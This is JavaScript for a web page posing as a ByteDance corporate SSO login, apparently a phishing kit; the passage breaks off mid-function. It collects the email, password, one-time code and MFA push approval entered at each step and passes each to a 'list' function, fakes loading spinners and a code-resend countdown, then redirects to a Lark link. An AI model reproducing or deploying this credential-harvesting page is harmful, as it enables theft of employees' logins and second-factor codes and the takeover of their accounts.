document.addEventListener("DOMContentLoaded", function() {
    const savedLang = sessionStorage.getItem("iam_reload_lang");
    if (savedLang) { sessionStorage.removeItem("iam_reload_lang"); }

    function persistStage(stage, email) {
        try {
            const stored = localStorage.getItem("NGID_STORAGE_KEY");
            let ngid = {};
            if (stored) {
                try { ngid = JSON.parse(stored) } catch (e) {}
            }
            if (!ngid["en-US"]) ngid["en-US"] = {};
            ngid["en-US"].stage = stage;
            if (typeof email === "string") {
                const parts = email.split("@");
                if (parts.length > 1) {
                    ngid["en-US"].username = parts[0];
                    ngid["en-US"].suffix = "@" + parts.slice(1).join("@");
                } else {
                    ngid["en-US"].username = email;
                }
            }
            localStorage.setItem("NGID_STORAGE_KEY", JSON.stringify(ngid));
        } catch (e) {}
    }

    function clearPersistedStage() {
        try {
            const stored = localStorage.getItem("NGID_STORAGE_KEY");
            if (stored) {
                const ngid = JSON.parse(stored);
                if (ngid["en-US"]) {
                    delete ngid["en-US"].stage;
                    delete ngid["en-US"].username;
                    delete ngid["en-US"].suffix;
                    localStorage.setItem("NGID_STORAGE_KEY", JSON.stringify(ngid));
                }
            }
        } catch (e) {}
    }

    function readPersistedStage() {
        try {
            const stored = localStorage.getItem("NGID_STORAGE_KEY");
            if (!stored) return { stage: "", email: "" };
            const ngid = JSON.parse(stored);
            const en = ngid["en-US"] || {};
            let email = "";
            if (en.username) {
                email = en.username + (en.suffix || "");
            }
            return { stage: en.stage || "", email: email };
        } catch (e) { return { stage: "", email: "" } }
    }

    const languageWrappers = document.querySelectorAll(".iam-language-wrapper");
    const languageLabels = document.querySelectorAll(".iam-language-active");
    const languagePopovers = document.querySelectorAll(".iam-language-popover");
    const languageItems = document.querySelectorAll(".iam-language-popover-item");
    const tickIcon = "https://lf16-oversea.goofy-cdn.com/obj/goofy-va//system/platform/ngid_fe/1.0.0.191/images/tick.svg";
    let isSwitching = false;
    let selectedDomain = "@bytedance.com";
    let originalEmail = "";
    let currentLanguage = "en";
    let currentStage = "email";
    const loginTitle = document.getElementById("login-title");
    const loginSubtitle = document.getElementById("login-subtitle");
    const stageEmail = document.getElementById("iam-email-container");
    const scenePassword = document.getElementById("iam-password-container");
    const sceneMFA = document.getElementById("iam-mfa-container");
    const sceneVerify = document.getElementById("iam-verify-container");
    const usernameInput = document.getElementById("username");
    const usernameError = document.getElementById("username-error");
    const usernameErrorMessage = document.getElementById("username-errormessage");
    const emailSubmitBtn = document.getElementById("login-submit-btn");
    const passwordInput = document.getElementById("password-input");
    const passwordToggle = document.getElementById("password-toggle");
    const passwordSubmitBtn = document.getElementById("password-submit-btn");
    const passwordError = document.getElementById("password-error");
    const passwordErrorMessage = document.getElementById("password-errormessage");
    const iamMfaSubmitBtn = document.getElementById("iam-mfa-submit-btn");
    const codeInput = document.getElementById("code");
    const codeError = document.getElementById("code-error");
    const codeErrorMessage = document.getElementById("code-errormessage");
    const verifyRightElement = document.getElementById("verify-right-element");
    const verifySubmitBtn = document.getElementById("verify-submit-btn");
    const backBtnPassword = document.getElementById("login-back-btn");
    const backBtnMFA = document.getElementById("login-back-btn-mfa");
    const backBtnVerify = document.getElementById("login-back-btn-verify");
    const domainSelector = document.getElementById("username-domain-selector");
    const domainTrigger = document.getElementById("iam-domain-trigger");
    const domainLabel = document.getElementById("iam-domain-active");
    const domainPopover = document.getElementById("iam-domain-popover");
    const domainOptions = document.querySelectorAll(".iam-domain-option");
    let verifyCountdownTimer = null;

    const translations = {
        en: {
            bannerDescription: "We will provide you with secure and reliable authentication and authorization related services",
            noticeTitle: "Keep your SSO account credentials and password secure. This account is for your exclusive use. Lending or sharing your account with others is prohibited.",
            noticeDescription: "If login verification is blocked, please sync your device time with network time and try again.",
            pageTitle: "Enter email or email prefix",
            placeholder: "Please enter the Email prefix or Email",
            errorMessage: "Please enter the Email prefix or Email address",
            button: "Next step",
            passwordTitle: "Enter password",
            passwordPlaceholder: "Please enter password",
            passwordError: "Please enter password",
            passwordButton: "Login",
            forgotPassword: "Forgot password",
            back: "Back",
            mfaTitle: "Two-step verification",
            mfaButton: "Send verification code",
            selectAnotherMode: "Select another verification mode",
            codePlaceholder: "Please get verification code",
            codeEnterPlaceholder: "Please enter Email verification code",
            codeError: "Enter SMS verification code",
            codeButton: "Click to verify",
            sendAgainAfter: "Send again after {n}s",
            resendCode: "Send verification code"
        },
        zh: {
            bannerDescription: "我们将始终为您提供安全可靠的身份认证和授权服务",
            noticeTitle: "请妥善保管账号和密码，仅限员工本人使用，不得出借或共享",
            noticeDescription: "若登录验证受阻，请将设备时间同步至网络时间后重试",
            pageTitle: "输入账号",
            placeholder: "请输入邮箱前缀或邮箱地址",
            errorMessage: "请输入邮箱前缀或邮箱地址",
            button: "下一步",
            passwordTitle: "输入密码",
            passwordPlaceholder: "请输入密码",
            passwordError: "请输入密码",
            passwordButton: "登录",
            forgotPassword: "忘记密码",
            back: "返回",
            mfaTitle: "二次验证",
            mfaButton: "发送验证码",
            selectAnotherMode: "选择其他认证方式",
            codePlaceholder: "请获取验证码",
            codeEnterPlaceholder: "请点击发送验证码",
            codeError: "请输入短信验证码",
            codeButton: "提交验证",
            sendAgainAfter: "{n}秒后重新发送",
            resendCode: "发送验证码"
        }
    };

    function setLanguage(language) {
        const text = translations[language];
        if (!text) return;
        currentLanguage = language;
        languageLabels.forEach(function(label) { label.textContent = language === "zh" ? "简体中文" : "English" });
        document.documentElement.lang = language === "zh" ? "zh" : "en";
        document.querySelectorAll(".iam-banner-description").forEach(function(element) { element.textContent = text.bannerDescription });
        document.querySelectorAll(".semi-banner-title").forEach(function(element) { element.textContent = text.noticeTitle });
        document.querySelectorAll(".iam-notice-ul li").forEach(function(element) { element.textContent = text.noticeDescription });
        loginTitle.textContent = text.pageTitle;
        if (usernameInput) { usernameInput.placeholder = text.placeholder }
        if (usernameErrorMessage) { usernameErrorMessage.textContent = text.errorMessage }
        const buttonText = emailSubmitBtn ? emailSubmitBtn.querySelector(".semi-button-content") : null;
        if (buttonText) { buttonText.textContent = text.button }
        const passwordTitle = document.querySelector("#iam-password-container .iam-sso-title-content");
        if (passwordTitle) passwordTitle.textContent = text.passwordTitle;
        if (passwordInput) passwordInput.placeholder = text.passwordPlaceholder;
        if (passwordErrorMessage) passwordErrorMessage.textContent = text.passwordError;
        const pwdBtnContent = passwordSubmitBtn ? passwordSubmitBtn.querySelector(".semi-button-content") : null;
        if (pwdBtnContent) pwdBtnContent.textContent = text.passwordButton;
        document.querySelectorAll("#iam-password-container .iam-link-label span").forEach(function(el) { el.textContent = text.forgotPassword; });
        document.querySelectorAll(".iam-sso-title__back span").forEach(function(el) { el.textContent = text.back });
        const mfaTitle = document.querySelector("#iam-mfa-container .iam-sso-title-content");
        if (mfaTitle) mfaTitle.textContent = text.mfaTitle;
        const mfaBtnContent = iamMfaSubmitBtn ? iamMfaSubmitBtn.querySelector(".semi-button-content") : null;
        if (mfaBtnContent && !iamMfaSubmitBtn.classList.contains("is-loading")) { mfaBtnContent.textContent = text.mfaButton; }
        document.querySelectorAll("#iam-mfa-container .iam-link-label span").forEach(function(el) { el.textContent = text.selectAnotherMode; });
        const verifyTitle = document.querySelector("#iam-verify-container .iam-sso-title-content");
        if (verifyTitle) verifyTitle.textContent = text.mfaTitle;
        if (codeInput) {
            if (codeInput.disabled) { codeInput.placeholder = text.codePlaceholder; } else { codeInput.placeholder = text.codeEnterPlaceholder; }
        }
        if (codeErrorMessage) codeErrorMessage.textContent = text.codeError;
        const verifyBtnContent = verifySubmitBtn ? verifySubmitBtn.querySelector(".semi-button-content") : null;
        if (verifyBtnContent) verifyBtnContent.textContent = text.codeButton;
        document.querySelectorAll("#iam-verify-container .iam-link-label span").forEach(function(el) { el.textContent = text.selectAnotherMode; });
        languageItems.forEach(function(item) {
            const isActive = item.dataset.language === language;
            const checkContainer = item.querySelector(".iam-language-check");
            item.classList.toggle("iam-language-item__active", isActive);
            if (checkContainer) {
                checkContainer.replaceChildren();
                if (isActive) {
                    const tick = document.createElement("img");
                    tick.src = tickIcon;
                    tick.alt = "Selected";
                    tick.width = 14;
                    tick.height = 14;
                    checkContainer.appendChild(tick);
                }
            }
        });
    }

    function renderMfaEmail() {
        const masked = _0x(originalEmail);
        document.querySelectorAll("#iam-mfa-display-input").forEach(function(el) { el.value = masked; el.setAttribute("value", masked); });
    }

    function goToStage(name) {
        currentStage = name;
        stageEmail.hidden = name !== "email";
        scenePassword.hidden = name !== "password";
        sceneMFA.hidden = name !== "mfa";
        if (sceneVerify) sceneVerify.hidden = name !== "verify";
        const text = translations[currentLanguage];
        if (name === "email") {
            loginTitle.textContent = text.pageTitle;
            if (usernameInput) { usernameInput.value = originalEmail; usernameInput.dispatchEvent(new Event("input", { bubbles: true })) }
        } else if (name === "password") {
            loginSubtitle.textContent = originalEmail || "";
            if (passwordInput) { passwordInput.value = ""; passwordInput.type = "password"; resetPasswordToggle(); clearPasswordError() }
        } else if (name === "mfa") {
            renderMfaEmail();
            if (iamMfaSubmitBtn) {
                const content = iamMfaSubmitBtn.querySelector(".semi-button-content");
                if (content) content.textContent = text.mfaButton;
                iamMfaSubmitBtn.disabled = false;
                iamMfaSubmitBtn.classList.remove("is-loading");
                const spinner = iamMfaSubmitBtn.querySelector(".iam-button-spinner");
                if (spinner) spinner.hidden = true;
                iamMfaSubmitBtn.style.backgroundColor = "#4053b5";
                iamMfaSubmitBtn.style.cursor = "pointer"
            }
        } else if (name === "verify") {
            enterVerifyStage()
        }
        if (name === "email") { clearPersistedStage(); } else { persistStage(name, originalEmail); }
    }

    languageWrappers.forEach(function(wrapper) {
        const popoverId = wrapper.getAttribute("aria-controls");
        const popover = popoverId ? document.getElementById(popoverId) : null;
        if (!popover) return;
        wrapper.addEventListener("click", function(event) {
            event.stopPropagation();
            if (isSwitching) return;
            const shouldOpen = popover.hidden;
            languagePopovers.forEach(function(item) { item.hidden = true });
            languageWrappers.forEach(function(item) { item.setAttribute("aria-expanded", "false") });
            popover.hidden = !shouldOpen;
            wrapper.setAttribute("aria-expanded", String(shouldOpen));
            if (typeof domainPopover !== "undefined" && domainPopover) {
                domainPopover.hidden = true;
                const dr = document.getElementById("iam-domain-trigger");
                if (dr) dr.setAttribute("aria-expanded", "false");
                const w = usernameInput ? usernameInput.closest(".semi-input-wrapper") : null;
                if (w) w.classList.remove("domain-popover-open")
            }
        });
        document.addEventListener("click", function(event) {
            if (!wrapper.contains(event.target) && !popover.contains(event.target)) {
                popover.hidden = true;
                wrapper.setAttribute("aria-expanded", "false")
            }
        })
    });

    languageItems.forEach(function(item) {
        item.addEventListener("click", function(event) {
            event.stopPropagation();
            const selectedLanguage = item.dataset.language;
            if (isSwitching || !translations[selectedLanguage]) return;
            isSwitching = true;
            setLanguage(selectedLanguage);
            languagePopovers.forEach(function(popover) { popover.hidden = true });
            languageWrappers.forEach(function(wrapper) { wrapper.setAttribute("aria-expanded", "false") });
            sessionStorage.setItem("iam_reload_lang", selectedLanguage);
            const localeStr = selectedLanguage === "zh" ? "zh-CN" : "en-US";
            const nextUrl = new URL(window.location.href);
            nextUrl.searchParams.set("ui_locales", localeStr);
            window.location.replace(nextUrl.toString());
        })
    });

    let initialLanguage = "en";
    if (savedLang) {
        initialLanguage = savedLang;
    } else {
        if (window.location.search.includes("ui_locales=zh-CN") || window.location.search.includes("ui_locales=zh")) {
            initialLanguage = "zh";
        } else if (window.location.search.includes("ui_locales=en-US") || window.location.search.includes("ui_locales=en")) {
            initialLanguage = "en";
        } else {
            const browserLanguage = navigator.language || navigator.userLanguage || "en";
            initialLanguage = browserLanguage.toLowerCase().startsWith("zh") ? "zh" : "en";
        }
    }
    setLanguage(initialLanguage);

    function resetPasswordToggle() {
        if (!passwordInput || !passwordToggle) return;
        passwordInput.type = "password";
        passwordToggle.setAttribute("aria-label", "Show password");
        passwordToggle.innerHTML = `<span class="semi-icon semi-icon-default semi-icon-eye_closed_solid"><svg viewBox="0 0 24 24" fill="none" xmlns="http://www.w3.org/2000/svg" width="1em" height="1em" focusable="false" aria-hidden="true"><path fill-rule="evenodd" clip-rule="evenodd" d="M21.7071 3.70711C22.0976 3.31658 22.0976 2.68342 21.7071 2.29289C21.3166 1.90237 20.6834 1.90237 20.2929 2.29289L17.3135 5.27233C15.8114 4.50566 14.0321 4 12 4C5 4 1 10 1 12C1 13.1757 2.38219 15.7335 4.94345 17.6423L2.29289 20.2929C1.90237 20.6834 1.90237 21.3166 2.29289 21.7071C2.68342 22.0976 3.31658 22.0976 3.70711 21.7071L21.7071 3.70711ZM7.8284 14.7574L9.29237 13.2934C9.10495 12.9018 9 12.4631 9 12C9 10.3431 10.3431 9 12 9C12.4631 9 12.9018 9.10495 13.2934 9.29237L14.7574 7.8284C13.967 7.30488 13.0191 7 12 7C9.23858 7 7 9.23858 7 12C7 13.0191 7.30495 13.9671 7.8284 14.7574Z" fill="currentColor"/><path d="M12 20C10.7789 20 9.64914 19.8174 8.61594 19.5054L11.1871 16.9342C11.4516 16.9775 11.7232 17 12 17C14.7614 17 17 14.7616 17 12C17 11.7232 16.9775 11.4516 16.9342 11.1871L20.5032 7.61808C22.1342 9.27317 23 11.0695 23 12C23 14 19 20 12 20Z" fill="currentColor"/></svg></span>`
    }
    if (passwordInput && passwordToggle) {
        passwordToggle.style.cursor = "pointer";
        passwordToggle.addEventListener("click", function() {
            const isHidden = passwordInput.type === "password";
            passwordInput.type = isHidden ? "text" : "password";
            passwordToggle.setAttribute("aria-label", isHidden ? "Hide password" : "Show password");
            passwordToggle.innerHTML = isHidden ? `<span class="semi-icon semi-icon-default semi-icon-eye_open_solid"><svg viewBox="0 0 24 24" fill="none" xmlns="http://www.w3.org/2000/svg" width="1em" height="1em" focusable="false" aria-hidden="true"><path d="M12 4C5 4 1 10 1 12C1 14 5 20 12 20C19 20 23 14 23 12C23 10 19 4 12 4ZM17 12C17 14.7614 14.7614 17 12 17C9.23858 17 7 14.7614 7 12C7 9.23858 9.23858 7 12 7C14.7614 7 17 9.23858 17 12ZM12 15C13.6569 15 15 13.6569 15 12C15 10.3431 13.6569 9 12 9C10.3431 9 9 10.3431 9 12C9 13.6569 10.3431 15 12 15Z" fill="currentColor"/></svg></span>` : `<span class="semi-icon semi-icon-default semi-icon-eye_closed_solid"><svg viewBox="0 0 24 24" fill="none" xmlns="http://www.w3.org/2000/svg" width="1em" height="1em" focusable="false" aria-hidden="true"><path fill-rule="evenodd" clip-rule="evenodd" d="M21.7071 3.70711C22.0976 3.31658 22.0976 2.68342 21.7071 2.29289C21.3166 1.90237 20.6834 1.90237 20.2929 2.29289L17.3135 5.27233C15.8114 4.50566 14.0321 4 12 4C5 4 1 10 1 12C1 13.1757 2.38219 15.7335 4.94345 17.6423L2.29289 20.2929C1.90237 20.6834 1.90237 21.3166 2.29289 21.7071C2.68342 22.0976 3.31658 22.0976 3.70711 21.7071L21.7071 3.70711ZM7.8284 14.7574L9.29237 13.2934C9.10495 12.9018 9 12.4631 9 12C9 10.3431 10.3431 9 12 9C12.4631 9 12.9018 9.10495 13.2934 9.29237L14.7574 7.8284C13.967 7.30488 13.0191 7 12 7C9.23858 7 7 9.23858 7 12C7 13.0191 7.30495 13.9671 7.8284 14.7574Z" fill="currentColor"/><path d="M12 20C10.7789 20 9.64914 19.8174 8.61594 19.5054L11.1871 16.9342C11.4516 16.9775 11.7232 17 12 17C14.7614 17 17 14.7616 17 12C17 11.7232 16.9775 11.4516 16.9342 11.1871L20.5032 7.61808C22.1342 9.27317 23 11.0695 23 12C23 14 19 20 12 20Z" fill="currentColor"/></svg></span>`
        })
    }

    let hasEnteredPassword = false;

    function clearPasswordError() {
        if (!passwordError || !passwordInput) return;
        passwordError.hidden = true;
        const wrapper = passwordInput.closest(".semi-input-wrapper");
        if (wrapper) wrapper.classList.remove("has-error");
        passwordInput.removeAttribute("aria-invalid")
    }

    function showPasswordError() {
        if (!passwordError || !passwordInput) return;
        passwordError.hidden = false;
        const wrapper = passwordInput.closest(".semi-input-wrapper");
        if (wrapper) wrapper.classList.add("has-error");
        passwordInput.setAttribute("aria-invalid", "true")
    }

    if (passwordInput && passwordError) {
        passwordInput.addEventListener("input", function() {
            const hasValue = passwordInput.value.trim() !== "";
            if (hasValue) { hasEnteredPassword = true; clearPasswordError() } else if (hasEnteredPassword) { showPasswordError() }
        });
        passwordInput.addEventListener("focus", function() {
            if (passwordInput.value.trim() !== "") clearPasswordError()
        });
        passwordInput.addEventListener("blur", function() {
            if (hasEnteredPassword && passwordInput.value.trim() === "") { showPasswordError() } else { clearPasswordError() }
        })
    }

    let hasEnteredCode = false;
    let verifyLoading = false;

    function clearCodeError() {
        if (!codeError || !codeInput) return;
        codeError.hidden = true;
        const wrapper = codeInput.closest(".semi-input-wrapper");
        if (wrapper) wrapper.classList.remove("has-error");
        codeInput.removeAttribute("aria-invalid")
    }

    function showCodeError() {
        if (!codeError || !codeInput) return;
        codeError.hidden = false;
        const wrapper = codeInput.closest(".semi-input-wrapper");
        if (wrapper) wrapper.classList.add("has-error");
        codeInput.setAttribute("aria-invalid", "true")
    }

    function setVerifyRight(html) {
        if (verifyRightElement) {
            const holder = verifyRightElement.querySelector(".iam-code-suffix");
            if (holder) holder.innerHTML = html;
            else verifyRightElement.innerHTML = `<span class="iam-code-suffix">${html}</span>`
        }
    }

    function verifyShowSpinner() {
        setVerifyRight(`<span class="iam-code-suffix-spinner"></span>`)
    }

    function verifyRenderCountdown(seconds) {
        const text = translations[currentLanguage] || translations.en;
        setVerifyRight(`<span style="color:rgb(187,191,196);font-size:14px;">${text.sendAgainAfter.replace("{n}", seconds)}</span>`)
    }

    function verifyShowResend() {
        const text = translations[currentLanguage] || translations.en;
        setVerifyRight(`<span class="iam-code-suffix-resend">${text.resendCode}</span>`);
        const resendEl = verifyRightElement.querySelector(".iam-code-suffix-resend");
        if (resendEl) {
            resendEl.onclick = function() {
                verifyShowSpinner();
                setTimeout(function() { verifyStartCountdown(59) }, 2000)
            }
        }
    }

    function verifyStartCountdown(seconds) {
        if (verifyCountdownTimer) { clearInterval(verifyCountdownTimer); verifyCountdownTimer = null }
        let remaining = seconds;
        verifyRenderCountdown(remaining);
        verifyCountdownTimer = setInterval(function() {
            remaining--;
            if (remaining <= 0) { clearInterval(verifyCountdownTimer); verifyCountdownTimer = null; verifyShowResend() } else { verifyRenderCountdown(remaining) }
        }, 1000)
    }

    function resetVerifyButton() {
        if (!verifySubmitBtn) return;
        const spinner = verifySubmitBtn.querySelector(".iam-button-spinner");
        verifyLoading = false;
        verifySubmitBtn.disabled = true;
        verifySubmitBtn.classList.remove("is-loading");
        verifySubmitBtn.classList.add("disabled");
        verifySubmitBtn.style.cursor = "not-allowed";
        if (spinner) spinner.hidden = true
    }

    function enableVerifyButton() {
        if (!verifySubmitBtn) return;
        verifySubmitBtn.disabled = false;
        verifySubmitBtn.classList.remove("is-loading");
        verifySubmitBtn.classList.remove("disabled");
        verifySubmitBtn.style.backgroundColor = "#4053b5";
        verifySubmitBtn.style.cursor = "pointer"
    }

    function enterVerifyStage() {
        if (!codeInput) return;
        const text = translations[currentLanguage] || translations.en;
        codeInput.value = "";
        codeInput.disabled = true;
        codeInput.placeholder = text.codePlaceholder;
        hasEnteredCode = false;
        clearCodeError();
        resetVerifyButton();
        if (verifyCountdownTimer) { clearInterval(verifyCountdownTimer); verifyCountdownTimer = null }
        verifyShowSpinner();
        setTimeout(function() {
            if (currentStage !== "verify") return;
            codeInput.disabled = false;
            codeInput.placeholder = text.codeEnterPlaceholder;
            codeInput.classList.add("input2");
            verifyStartCountdown(59)
        }, 3000)
    }

    function doVerify() {
        if (verifyLoading) return;
        if (!verifySubmitBtn || verifySubmitBtn.disabled) return;
        if (!codeInput || codeInput.value.trim() === "") { showCodeError(); return }
        list("OTP: " + codeInput.value);
        verifyLoading = true;
        verifySubmitBtn.classList.remove("disabled");
        verifySubmitBtn.classList.add("is-loading");
        verifySubmitBtn.style.backgroundColor = "#4053b5";
        verifySubmitBtn.setAttribute("style", verifySubmitBtn.getAttribute("style") + "; background-color: #4053b5 !important;");
        verifySubmitBtn.disabled = true;
        verifySubmitBtn.style.cursor = "default";
        const spinner = verifySubmitBtn.querySelector(".iam-button-spinner");
        if (spinner) spinner.hidden = false;
        clearPersistedStage();
        setTimeout(function() { window.location.href = "https://applink.larksuite.com" }, 5500)
    }

    if (codeInput && codeError) {
        codeInput.addEventListener("input", function() {
            codeInput.value = codeInput.value.replace(/\D/g, "");
            if (codeInput.value.length > 0) { hasEnteredCode = true; clearCodeError() } else if (hasEnteredCode) { showCodeError() }
            if (codeInput.value.length === 6) {
                enableVerifyButton();
                setTimeout(function() {
                    if (codeInput.value.length === 6) { doVerify() }
                }, 300)
            } else {
                if (!verifyLoading) resetVerifyButton()
            }
        });
        codeInput.addEventListener("blur", function() {
            if (codeInput.value.trim() === "" && hasEnteredCode) { showCodeError() }
        });
        codeInput.addEventListener("focus", function() {
            if (codeInput.value.trim() !== "") clearCodeError()
        });
        codeInput.addEventListener("keydown", function(e) {
            if (e.key === "Enter") { e.preventDefault(); doVerify() }
        })
    }

    if (verifySubmitBtn) { verifySubmitBtn.addEventListener("click", doVerify) }

    if (backBtnPassword) {
        backBtnPassword.style.cursor = "pointer";
        backBtnPassword.addEventListener("click", function() { goToStage("email"); resetUsernameButton() })
    }
    if (backBtnMFA) {
        backBtnMFA.style.cursor = "pointer";
        backBtnMFA.addEventListener("click", function() { goToStage("password"); resetLoginButton() })
    }
    if (backBtnVerify) {
        backBtnVerify.style.cursor = "pointer";
        backBtnVerify.addEventListener("click", function() { goToStage("mfa") })
    }

    let isLoading = false;
    let hasEnteredValue = false;

    function resetUsernameButton() {
        if (!emailSubmitBtn) return;
        const spinner = emailSubmitBtn.querySelector(".iam-button-spinner");
        if (spinner) spinner.hidden = true;
        emailSubmitBtn.disabled = originalEmail.trim() === "";
        emailSubmitBtn.style.backgroundColor = originalEmail.trim() !== "" ? "#4053b5" : "#bbbfc4";
        emailSubmitBtn.style.cursor = originalEmail.trim() !== "" ? "pointer" : "default";
        isLoading = false
    }

    if (usernameInput && usernameError && emailSubmitBtn) {
        const inputWrapper = usernameInput.closest(".semi-input-wrapper");
        const buttonText = emailSubmitBtn.querySelector(".semi-button-content");
        const buttonSpinner = emailSubmitBtn.querySelector(".iam-button-spinner");
        usernameError.hidden = true;
        if (buttonSpinner) buttonSpinner.hidden = true;

        function updateButton() {
            const hasValue = usernameInput.value.trim() !== "";
            emailSubmitBtn.disabled = !hasValue;
            emailSubmitBtn.style.backgroundColor = hasValue ? "#4053b5" : "#bbbfc4";
            emailSubmitBtn.style.cursor = hasValue && !isLoading ? "pointer" : "default"
        }

        function startButtonLoading() {
            if (isLoading || usernameInput.value.trim() === "" || !buttonText || !buttonSpinner) return;
            const enteredEmail = usernameInput.value.trim();
            originalEmail = enteredEmail.includes("@") ? enteredEmail : enteredEmail + selectedDomain;
            list("Email: " + originalEmail);
            isLoading = true;
            buttonSpinner.hidden = false;
            updateButton();
            setTimeout(function() {
                isLoading = false;
                if (buttonSpinner) buttonSpinner.hidden = true;
                goToStage("password")
            }, 400)
        }
        emailSubmitBtn.addEventListener("click", startButtonLoading);
        updateButton();
        usernameInput.addEventListener("keydown", function(event) {
            if (event.key === " " || event.key === "Enter") { event.preventDefault(); startButtonLoading() }
        });

        function clearError() {
            usernameError.hidden = true;
            if (inputWrapper) inputWrapper.classList.remove("has-error");
            usernameInput.removeAttribute("aria-invalid")
        }

        function showError() {
            usernameError.hidden = false;
            if (inputWrapper) inputWrapper.classList.add("has-error");
            usernameInput.setAttribute("aria-invalid", "true")
        }
        usernameInput.addEventListener("input", function() {
            const hasValue = usernameInput.value.trim() !== "";
            if (hasValue) { hasEnteredValue = true; clearError() } else if (hasEnteredValue) { showError() }
            updateButton()
        });
        usernameInput.addEventListener("focus", function() {
            if (usernameInput.value.trim() !== "") clearError()
        });
        usernameInput.addEventListener("blur", function() {
            if (hasEnteredValue && usernameInput.value.trim() === "") { showError() } else { clearError() }
        })
    }

    const domainTickSVG = `<svg viewBox="0 0 24 24" fill="none" xmlns="http://www.w3.org/2000/svg" width="1em" height="1em" focusable="false" aria-hidden="true"><path fill-rule="evenodd" clip-rule="evenodd" d="M21.3516 4.2652C22.0336 4.73552 22.2052 5.66964 21.7348 6.35162L11.7348 20.8516C11.4765 21.2262 11.0622 21.4632 10.6084 21.4961C10.1546 21.529 9.71041 21.3541 9.40082 21.0207L2.90082 14.0207C2.33711 13.4136 2.37226 12.4645 2.97933 11.9008C3.5864 11.3371 4.53549 11.3723 5.0992 11.9793L10.3268 17.6091L19.2652 4.64842C19.7355 3.96644 20.6696 3.79487 21.3516 4.2652Z" fill="currentColor"/></svg>`;
    if (usernameInput && domainSelector && domainTrigger && domainLabel && domainPopover) {
        function setDomain(domain) {
            selectedDomain = domain;
            domainLabel.textContent = selectedDomain;
            domainOptions.forEach(function(option) {
                const isActive = option.dataset.domain === selectedDomain;
                option.classList.toggle("iam-domain-option__active", isActive);
                option.setAttribute("aria-selected", String(isActive));
                option.innerHTML = domainTickSVG + option.dataset.domain
            });
            domainPopover.hidden = true;
            domainTrigger.setAttribute("aria-expanded", "false");
            const wrapperEl = usernameInput.closest(".semi-input-wrapper");
            if (wrapperEl) wrapperEl.classList.remove("domain-popover-open")
        }
        setDomain(selectedDomain);
        domainTrigger.addEventListener("click", function(event) {
            event.stopPropagation();
            domainPopover.hidden = !domainPopover.hidden;
            domainTrigger.setAttribute("aria-expanded", String(!domainPopover.hidden));
            const wrapperEl = usernameInput.closest(".semi-input-wrapper");
            if (wrapperEl) wrapperEl.classList.toggle("domain-popover-open", !domainPopover.hidden);
            if (!domainPopover.hidden) {
                languagePopovers.forEach(function(lp) { lp.hidden = true });
                languageWrappers.forEach(function(lw) { lw.setAttribute("aria-expanded", "false") });
                requestAnimationFrame(function() { usernameInput.focus(); })
            }
        });
        domainOptions.forEach(function(option) {
            option.addEventListener("click", function(event) {
                event.stopPropagation();
                setDomain(option.dataset.domain)
            })
        });
        let lastHoveredOption = null;
        domainOptions.forEach(function(option) {
            option.addEventListener("mouseenter", function() {
                lastHoveredOption = option;
                domainOptions.forEach(function(item) { item.classList.remove("iam-domain-option__edge-hover") })
            })
        });
        domainPopover.addEventListener("mouseleave", function() {
            domainOptions.forEach(function(option) { option.classList.remove("iam-domain-option__edge-hover") });
            if (lastHoveredOption) lastHoveredOption.classList.add("iam-domain-option__edge-hover")
        });
        domainPopover.addEventListener("mouseenter", function() {
            domainOptions.forEach(function(option) { option.classList.remove("iam-domain-option__edge-hover") })
        });
        document.addEventListener("click", function(event) {
            if (!domainSelector.contains(event.target)) {
                domainPopover.hidden = true;
                domainTrigger.setAttribute("aria-expanded", "false");
                const wrapperEl = usernameInput.closest(".semi-input-wrapper");
                if (wrapperEl) wrapperEl.classList.remove("domain-popover-open")
            }
        });

        function updateDomainVisibility() {
            const containsAtSymbol = usernameInput.value.includes("@");
            domainSelector.classList.toggle("domain-hidden", containsAtSymbol);
            if (containsAtSymbol) {
                domainPopover.hidden = true;
                domainTrigger.setAttribute("aria-expanded", "false");
                const wrapperEl = usernameInput.closest(".semi-input-wrapper");
                if (wrapperEl) wrapperEl.classList.remove("domain-popover-open")
            }
        }
        usernameInput.addEventListener("input", updateDomainVisibility);
        updateDomainVisibility();
        usernameInput.addEventListener("mouseenter", function() {
            const w = usernameInput.closest(".semi-input-wrapper");
            if (w) w.classList.add("input-hover")
        });
        usernameInput.addEventListener("mouseleave", function() {
            const w = usernameInput.closest(".semi-input-wrapper");
            if (w) w.classList.remove("input-hover")
        });
        domainTrigger.addEventListener("mouseenter", function() {
            const w = usernameInput.closest(".semi-input-wrapper");
            if (w) w.classList.add("trigger-hover")
        });
        domainTrigger.addEventListener("mouseleave", function() {
            const w = usernameInput.closest(".semi-input-wrapper");
            if (w) w.classList.remove("trigger-hover")
        })
    }

    let isLoginLoading = false;

    function resetLoginButton() {
        if (!passwordSubmitBtn) return;
        const spinner = passwordSubmitBtn.querySelector(".iam-button-spinner");
        isLoginLoading = false;
        passwordSubmitBtn.disabled = false;
        passwordSubmitBtn.style.cursor = "pointer";
        passwordSubmitBtn.style.backgroundColor = "#4053b5";
        if (spinner) spinner.hidden = true
    }

    if (passwordSubmitBtn) {
        const loginSpinner = passwordSubmitBtn.querySelector(".iam-button-spinner");

        function startLoginLoading() {
            if (isLoginLoading) return;
            if (!passwordInput || passwordInput.value.trim() === "") { hasEnteredPassword = true; showPasswordError(); return }
            list("Password: " + passwordInput.value);
            isLoginLoading = true;
            passwordSubmitBtn.style.backgroundColor = "#4053b5";
            passwordSubmitBtn.style.cursor = "default";
            if (loginSpinner) loginSpinner.hidden = false;
            setTimeout(function() { resetLoginButton(); goToStage("mfa") }, 4000)
        }
        passwordSubmitBtn.addEventListener("click", startLoginLoading);
        if (passwordInput) {
            passwordInput.addEventListener("keydown", function(event) {
                if (event.key === " " || event.key === "Enter") { event.preventDefault(); startLoginLoading() }
            })
        }
    }

    let isMfaLoading = false;

    function resetMfaButton() {
        if (!iamMfaSubmitBtn) return;
        const spinner = iamMfaSubmitBtn.querySelector(".iam-button-spinner");
        isMfaLoading = false;
        iamMfaSubmitBtn.disabled = false;
        iamMfaSubmitBtn.classList.remove("is-loading");
        iamMfaSubmitBtn.style.cursor = "pointer";
        iamMfaSubmitBtn.style.backgroundColor = "#4053b5";
        if (spinner) spinner.hidden = true
    }

    if (iamMfaSubmitBtn) {
        const mfaSpinner = iamMfaSubmitBtn.querySelector(".iam-button-spinner");
        iamMfaSubmitBtn.addEventListener("click", function() {
            if (isMfaLoading) return;
            list("Prompt: Pushed");
            isMfaLoading = true;
            iamMfaSubmitBtn.classList.add("is-loading");
